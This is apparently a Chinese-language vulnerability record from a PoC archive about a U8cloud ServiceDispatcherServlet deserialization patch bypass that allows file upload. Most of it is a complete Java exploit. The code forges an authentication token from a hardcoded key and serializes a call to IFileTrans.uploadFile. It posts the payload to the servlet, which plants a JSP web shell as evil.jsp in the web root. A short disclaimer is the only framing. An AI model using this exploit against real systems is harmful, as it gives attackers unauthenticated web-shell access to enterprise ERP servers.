---
title: 关于U8cloud所有版本存在ServiceDispatcherServlet反序列化补丁绕过实现文件上传漏洞的安全公告
cve: ''
severity: 高危
type: ''
vendor: 用友
product: U8cloud
published: '2025-07-29'
poc: Public
language: http
source: https://security.yonyou.com/#/noticeInfo?id=720
biupoc_url: https://poc.biu.life/ti/30lseg_qskjeJoGjdZaELuTwYcEzfsEU94Xquv3WwicSxLMb9HVqlFlKkiF0jtrOChmLN-cj2yiiMVRD3BkfBcuedWdngGVnzodDii1dC472CsVmCBXcHbJ3ReDxS5K4GEOkNdUDDwA-R_3q9FGAH-hw9lI0chkPnuJVt6EluRJ4sFQaliqnLCeZ5eM5_qZBfQ
references:
- https://www.ufida168.com/case2_1/p-3000-6.html
- https://www.ufida168.com/case2/141.html
- https://blog.nsfocus.net/u8cloud-servicedispatcher/
- https://www.secrss.com/articles/59025
- https://www.h3c.com/cn/d_202310/1949410_30003_0.htm
- https://zhuanlan.zhihu.com/p/664992281
- https://www.cnblogs.com/cwkiller/p/19030876
- https://security.yonyou.com/#/patchInfo?foreignKey=7bd5b43e2c984a618b2b1d3f288110ae
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E6%8E%A5%E5%8F%A3ServiceDispatcherServlet%E5%AD%98%E5%9C%A8%E5%8F%8D%E5%BA%8F%E5%88%97%E6%BC%8F%E6%B4%9E.md
---

# 关于U8cloud所有版本存在ServiceDispatcherServlet反序列化补丁绕过实现文件上传漏洞的安全公告

> 数据来源：[BiuPoC](https://poc.biu.life/ti/30lseg_qskjeJoGjdZaELuTwYcEzfsEU94Xquv3WwicSxLMb9HVqlFlKkiF0jtrOChmLN-cj2yiiMVRD3BkfBcuedWdngGVnzodDii1dC472CsVmCBXcHbJ3ReDxS5K4GEOkNdUDDwA-R_3q9FGAH-hw9lI0chkPnuJVt6EluRJ4sFQaliqnLCeZ5eM5_qZBfQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：U8cloud
- **收录日期**：2025-07-29
- **PoC 状态**：Public

## 描述

攻击者通过利用易受攻击的代码，绕过鉴权并实现任意文件上传，造成严重的系统损害。

## PoC

```http
import nc.bs.framework.common.InvocationInfo;
import nc.bs.framework.comn.NetObjectOutputStream;
import nc.bs.framework.exception.FrameworkRuntimeException;
import nc.bs.framework.server.token.MD5Util;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;


public class ServiceDispatcherServlet {
    public static void main(String[] args) throws Exception {
        byte[] data = createData("./shell.jsp");
//        new FileOutputStream("./data").write(data);

        String userCode = "1";
        String service = "nc.itf.hr.tools.IFileTrans";
        String method = "uploadFile";
        Class[] classes = {byte[].class, String.class};
        Object[] params = {data, "webapps/u8c_web/evil.jsp"};
        InvocationInfo invocationInfo = new InvocationInfo(service, method, classes, params);
        invocationInfo.setUserCode(userCode);
        invocationInfo.setToken(genToken(userCode));
        FileOutputStream fos = new FileOutputStream("./ser1.bin");
        NetObjectOutputStream.writeObject(fos, invocationInfo);
        post();

//        byte[] bytes = Files.readAllBytes(Paths.get("./ser1.bin"));
//        String s = Base64.getEncoder().encodeToString(bytes);
//        System.out.println(s);
//        String s1 = genToken("1");
//        System.out.println(s1);


    }

    public static byte[] createData(String filePath) throws IOException {
        File file = new File(filePath);
        byte[] fileBytes = new byte[(int) file.length()];
        FileInputStream fis = new FileInputStream(file);
        fis.read(fileBytes);
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ZipOutputStream zos = new ZipOutputStream(baos);
        ZipEntry entry = new ZipEntry("compressed");
        zos.putNextEntry(entry);
        zos.write(fileBytes);
        zos.closeEntry();
        zos.close();
        return baos.toByteArray();
    }

    private static byte[] md5(byte[] key, byte[] tokens) {
        MessageDigest md = null;

        try {
            md = MessageDigest.getInstance("SHA-1");
            md.update(tokens);
            md.update(key);
            return md.digest();
        } catch (Exception var5) {
            Exception e = var5;
            throw new FrameworkRuntimeException("md5 error", e);
        }
    }

    public static String genToken(String userCode) {
        byte[] md5 = md5("ab7d823e-03ef-39c1-9947-060a0a08b931".getBytes(), userCode.getBytes());
        return MD5Util.byteToHexString(md5);
    }

    public static void post() throws Exception {
        // 目标 URL
        URL url = new URL("http://127.0.0.1:8051/ServiceDispatcherServlet");
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();

        // 配置请求
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/octet-stream");

        // 从 ser1.bin 读取序列化数据

        File file = new File("./ser1.bin");
        byte[] data = new byte[(int) file.length()];
        FileInputStream fis = new FileInputStream(file);
        fis.read(data);

        // 写入请求体
        try (OutputStream os = conn.getOutputStream()) {
            os.write(data);
            os.flush();
        }

        // 读取响应
        try (InputStream is = conn.getInputStream();
             BufferedReader br = new BufferedReader(new InputStreamReader(is))) {
            String line;
            while ((line = br.readLine()) != null) {
                System.out.println(line);
            }
        }

        conn.disconnect();
    }
}
```

独立文件：[`pocs/2025/2025_关于u8cloud所有版本存在servicedispatcherservlet反序列化补丁绕过实现文件上传漏洞的安全公告.http`](../../pocs/2025/2025_关于u8cloud所有版本存在servicedispatcherservlet反序列化补丁绕过实现文件上传漏洞的安全公告.http)


## 参考链接

- 来源：https://security.yonyou.com/#/noticeInfo?id=720
- https://www.ufida168.com/case2_1/p-3000-6.html
- https://www.ufida168.com/case2/141.html
- https://blog.nsfocus.net/u8cloud-servicedispatcher/
- https://www.secrss.com/articles/59025
- https://www.h3c.com/cn/d_202310/1949410_30003_0.htm
- https://zhuanlan.zhihu.com/p/664992281
- https://www.cnblogs.com/cwkiller/p/19030876
- https://security.yonyou.com/#/patchInfo?foreignKey=7bd5b43e2c984a618b2b1d3f288110ae
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E6%8E%A5%E5%8F%A3ServiceDispatcherServlet%E5%AD%98%E5%9C%A8%E5%8F%8D%E5%BA%8F%E5%88%97%E6%BC%8F%E6%B4%9E.md
